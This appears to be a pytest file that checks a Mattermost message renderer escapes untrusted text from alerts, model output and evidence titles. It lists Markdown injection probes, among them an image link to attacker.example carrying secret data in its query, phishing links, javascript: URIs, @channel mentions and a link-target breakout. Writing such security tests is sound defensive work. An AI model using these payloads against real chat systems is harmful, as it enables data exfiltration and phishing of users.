"""Untrusted text in a Mattermost post is inert (security review M1): no link, image, preview,
emphasis, heading, table or mention can come from alert names, model text or evidence titles,
while the links RootTrail builds itself stay links."""

import re

import pytest
from pydantic import AnyUrl

from roottrail_delivery.mattermost.message_layout import render_markdown, safe_text
from roottrail_delivery.spi import AlertLine, EvidenceLink, SimilarIncidentLine
from roottrail_delivery.testing.contract import sample_message

_META = "\\[]()!*_`<>#|~"

PROBES = [
    "Restart pods ![x[1]](//attacker.example/p.png?d=secretdata)",
    "See [Fix[1]](attacker.example/login) now",
    "[" + "a" * 205 + "](attacker.example/x)",
    "img ![a](<//attacker.example/x.png>)",
    "auto <attacker.example> and www-ish attacker.example/x",
    "@\u200bchannel @channel \uff20channel",
    "go to https://attacker.example/login or http://10.0.0.1/x or www.attacker.example",
    "mailto:a@attacker.example javascript:alert(1) data:text/html,x",
    "[ref]: //attacker.example/x and [ref]",
    "# heading | a | b |\n---|---\n**bold** _it_ `code` ~~strike~~",
    "\\[escaped\\](attacker.example)",
]


def _unescaped(text: str, char: str) -> list[int]:
    """Positions of `char` not preceded by an odd number of backslashes."""
    out: list[int] = []
    for index, current in enumerate(text):
        if current != char:
            continue
        backslashes = len(text[:index]) - len(text[:index].rstrip("\\"))
        if backslashes % 2 == 0:
            out.append(index)
    return out


def assert_inert(text: str) -> None:
    for char in _META:
        if char == "\\":
            continue
        assert not _unescaped(text, char), f"unescaped {char!r} in {text!r}"
    assert "://" not in text
    assert "//" not in text
    assert not re.search(r"(?i)\bwww\.", text)
    assert not re.search(r"(?i)[a-z0-9-]\.[a-z][a-z0-9-]*[a-z]", text), text
    assert not re.search(r"@[A-Za-z0-9_.-]", text)
    assert "\n" not in text


@pytest.mark.parametrize("probe", PROBES)
def test_untrusted_text_is_inert(probe: str) -> None:
    assert_inert(safe_text(probe, limit=600))


@pytest.mark.parametrize("probe", PROBES)
def test_untrusted_text_is_inert_after_truncation(probe: str) -> None:
    for limit in range(5, 60, 7):
        out = safe_text(probe, limit=limit)
        assert len(out) <= limit
        assert_inert(out)


def test_safe_text_keeps_ordinary_text_readable() -> None:
    assert safe_text("Roll back deploy abc123") == "Roll back deploy abc123"
    assert safe_text("p95 latency 0.82 s > 0.5 s") == "p95 latency 0.82 s \\> 0.5 s"
    assert safe_text("high_error_rate") == "high\\_error\\_rate"
    assert "attacker[.]example" in safe_text("attacker.example").replace("\\", "")


def test_posted_message_has_only_roottrail_links() -> None:
    hostile = "![x](//attacker.example/p.png) [Fix](https://attacker.example) @channel"
    message = sample_message(
        alerts=(AlertLine(name=hostile, severity="critical"),),
        next_steps=(hostile,),
        limitations=(hostile,),
        key_evidence=(
            EvidenceLink(label="E3", title=hostile, url=AnyUrl("https://git.example/c/1")),
        ),
    )
    text = render_markdown(message)
    targets = re.findall(r"(?<!\\)\]\(([^)]*)\)", text)
    assert targets == [
        "https://git.example/c/1",
        "https://wiki.example/pm/1234",
        str(message.investigation_url),
    ]
    assert "attacker.example" not in text
    assert "@channel" not in text


def test_similar_incidents_are_labelled_with_source_and_postmortem_links() -> None:
    """US6-2/4, FR-043: "imported" label, the source and postmortem links, the mismatch noted;
    a hostile reference stays inert and a hostile link cannot end its Markdown target."""
    message = sample_message().model_copy(
        update={
            "similar": (
                SimilarIncidentLine(
                    reference="INC-1234",
                    provenance="imported",
                    occurred="2026-03",
                    matched=("alertname=HighErrorRate", "category=DEPLOY"),
                    url=AnyUrl("https://jira.example/browse/INC-1234"),
                    postmortem_url=AnyUrl("https://wiki.example/pm/1)[x](https://evil.example"),
                    contradicted=True,
                ),
                SimilarIncidentLine(
                    reference="[pwn](https://attacker.example)",
                    provenance="graded",
                    occurred="2026-11",
                ),
            )
        }
    )

    text = render_markdown(message)

    [line] = [x for x in text.splitlines() if x.startswith("**Similar incidents:**")]
    assert line.startswith(
        "**Similar incidents:** [INC-1234](https://jira.example/browse/INC-1234)"
        " (imported, 2026-03) - matched: alertname=HighErrorRate, category=DEPLOY"
        " - contradicted by current evidence - [postmortem](https://wiki.example/pm/1%29%5Bx%5D%28"
    )
    graded = line.split("; ", 1)[1]
    assert graded.endswith("(graded, 2026-11)")
    assert_inert(graded.removesuffix(" (graded, 2026-11)"))
